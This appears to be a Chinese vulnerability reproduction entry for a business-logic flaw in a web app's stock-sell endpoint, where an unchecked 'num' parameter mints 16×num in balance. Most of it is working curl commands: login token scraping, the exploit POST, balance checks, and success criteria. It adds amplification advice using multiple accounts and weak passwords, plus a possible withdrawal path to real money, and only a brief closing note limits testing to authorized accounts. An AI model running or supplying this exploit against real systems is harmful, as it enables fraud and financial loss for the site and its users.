# /mobile/jspost/stockexchange type=1：抛售数量 `num` 与持股解耦且无上限 → 凭空生成 16×num 数字人民币

## 0. 前置

- 一个可登录的普通会员账号（同站账号池中口令 `123456` 命中率约 12.5%，弱口令面另见同站 /signin 条目）。
- 该账号**当日尚未成功抛售**：每日额度 = 1 次、**账号级（不是 IP 级）**，`type=1` 与 `type=3` 共用。
- 直连源站：`requests(trust_env=False)` 或 `curl --noproxy '*'`，串行 ≥1.35s。
- 无需 `__token__`、无需 `Origin`/`Referer`、无需管理员权限、无需真实持股数量。

## 1. 登录并自证会话（跳过这步是本类目标最大假阴性来源）

```bash
H='https://<HOST>'; CJ=cj.txt
curl -sk --noproxy '*' -c $CJ "$H/signin" -o signin.html
TK=$(grep -oE 'name="__token__" value="[^"]+' signin.html | head -1 | sed 's/.*value="//')
curl -sk --noproxy '*' -b $CJ -c $CJ -X POST "$H/signin" \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data-urlencode "mobile=<会员手机号>" --data-urlencode "password=<口令>" \
  --data-urlencode "__token__=$TK"
# 期望：{"code":200,"msg":"登陆成功","url":"/index/index"}

curl -sk --noproxy '*' -b $CJ "$H/mobile/member/index" -o me.html
grep -o '<会员手机号>' me.html     # 必须命中，否则只是被 302 到登录页
```

## 2. 记录基线（复现判据的对照值，必须落盘）

```bash
curl -sk --noproxy '*' -b $CJ "$H/mobile/member/index" -o before.html
grep -oE '数字人民币[^0-9]*[0-9.]+' before.html   # 余额 M
grep -oE '数字股权[^0-9]*[0-9]+'   before.html   # 持股 N
curl -sk --noproxy '*' -b $CJ "$H/mobile/wallet/balancelist/type/1" -o t1_before.html
curl -sk --noproxy '*' -b $CJ "$H/mobile/wallet/balancelist/type/3" -o t3_before.html
# 确认当日无「抛售」流水（否则额度已用，换账号或次日）
```

## 3. 先证明「num ≤ 持股」只是前端 JS

```bash
curl -sk --noproxy '*' -b $CJ "$H/mobile/stock/exchange" -o ex.html
```

页面内联 JS：

```javascript
function nowpay(invest_balance){
  var num = parseInt($('#num').val()); invest_balance = parseInt(invest_balance);
  if (num > invest_balance) { layer.msg('超过你可卖的数量，请重新输入！'); return; }
  ...
  $.post("/mobile/jspost/stockexchange", {'num': num, 'type': type});
}
```

⇒ 服务端没有任何对应的校验分支。

## 4. 核心验证一：与持股解耦

账号 A：余额 `573000.00`，持股 `250`（当日未抛售）。

```bash
curl -sk --noproxy '*' -b $CJ -X POST "$H/mobile/jspost/stockexchange" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Referer: https://<HOST>/mobile/stock/exchange' \
  --data 'num=300&type=1'
```

```
HTTP 200 / 65B
{"code":402,"msg":"抛售成功","url":"\/mobile\/member\/index"}
```

读回：

```
type/1 余额 573000.00 → 577800.00（净 +4800 = 16×300）
type/3 余额 250 未变、无新流水
新增流水：抛售增加 -300.00（bal_after 577800.00）
          抛售增加 +5100.00（bal_after 578100.00）
```

⇒ 先入账 `17×num=5100`、再扣 `num=300`，净 **16×num**。

## 5. 核心验证二：无上限（单发凭空生成 1,600,000 元）

账号 B：余额 `568000.00`，持股 `200`（当日未抛售）。

```bash
# 5.1 零值对照：成功语但与零变动、且不消耗额度
curl ... --data 'num=0&type=1'
# → 200 / 65B {"code":402,"msg":"抛售成功"}，但余额 568000.00 不变、流水 1→1、股权 200 不变

# 5.2 上限验证：num = 持股 × 500
curl ... --data 'num=100000&type=1'
# → HTTP 200 / 65B {"code":402,"msg":"抛售成功","url":"\/mobile\/member\/index"}
```

读回：

```
member/index：数字人民币 2168000.00 / 数字股权 200
type/1 余额 568000.00 → 2168000.00（净 +1,600,000 = 16×100000）
新增流水：+1700000.00（bal_after 2268000.00）
          -100000.00（bal_after 2168000.00）
```

⇒ **`num` 达到持股的 500 倍仍无任何服务端上限**；流水顺序证明「先入账后扣款」，因此**余额也不构成兜底约束**（`num` 超过起始余额时扣款仍必然成功）。

## 6. 判据（缺一不可）

1. 成功语固定为 `{"code":402,"msg":"抛售成功"}` —— `code` 是 402，**别当失败**；
2. **必须读回**：`Δ数字人民币 = 16×num`，`Δ数字股权 = 0`（type=1）；
3. 新增流水必须是 `+17×num` 与 `-num` 两条，且 `+` 条在前；
4. 同账号二次成功后返回 50B `{"code":false,"msg":"今天已出售明天再来"}`（证明第一次真实消耗了额度）。

## 7. 额度口径与放大

- 每日额度 = **账号级** 1 次，非 IP 级：同一出口 IP 约 5 分钟内 3 个不同账号各成功 1 次。
- 持有 N 个账号 = 每日 N 次造币机会；每次量级由 `num` 自选。
- 同站 `15204456441` 存在「余额提现 -10.00」流水，说明数字人民币存在提现出口（受邀请/银行卡/额度多重门，未测）——若造币可提现则升级为真实资金损失。

## 8. 已排除的旁路（边界对照）

- **小数无套利**：`num=2.9&type=3` → 扣 2 股、入 34 元（扣股与入账同向 `floor`，不存在「扣 2 入 3」）。
- **其他 type 无可利用结算**：`type=2/4/5/6/7/8/9` → 39B `{"code":401,"msg":"股权数量不足"}` 且 8 个钱包零变动；`type=0` → 500 / 6651B 异常页。
- **仅 `type∈{1,3}` 有真实结算**；两条路径的差异只是扣哪个钱包，净增都是 16×num。

## 9. 与其他条目的关系（别当重复）

同一端点已入库的另一条（`szcp5w-mobile-jspost-stockexchange-get-write-csrf-client-typ`）讲的是 **auth-bypass 面**：纯 GET 即写、零 `__token__`、零 Origin/Referer、`type` 客户端可选，只记录到「type=1 净 +16/股（10 股净 +160）」这一小量级观察。

本条是**量级突破与业务逻辑根因**：`num` 既不受持股约束、也无任何上限，且「先入账后扣款」使余额不设防，单发可放大到任意数量级（实测 num=100000 → +160 万元）。两条互补，可分别用作「无凭据触发」和「最大危害证明」。

## 10. 失败 / 误判常见原因

1. 账号当日已抛售 → `{"code":false,"msg":"今天已出售明天再来"}`；换账号或次日。
2. `num` 超持股时若返回「股权数量不足」→ 目标已加固，本条不成立。
3. **只看「抛售成功」不读回** → 无法区分空结算（`num=0` 也回成功语）。
4. 会话已失效被 302 到登录页，却把登录页 200 当写成功 → 先做第 1 步自证。
5. 走代理 / 并发 → Cookie 错乱、频控误判；全程 `--noproxy '*'`、串行。
6. `type` 打错：`type=2/4/8` 在无持仓路径上恒「股权数量不足」，容易被误判为接口不可用。

## 11. 副作用与善后

该接口**无撤销入口**，抛售立即改变资金状态（钱包增加、股权可能减少），不可回滚。只在自建/授权账号上验证，从小到大（先 `num=0` 对照、再小量、最后才做量级验证），并如实登记账号级副作用。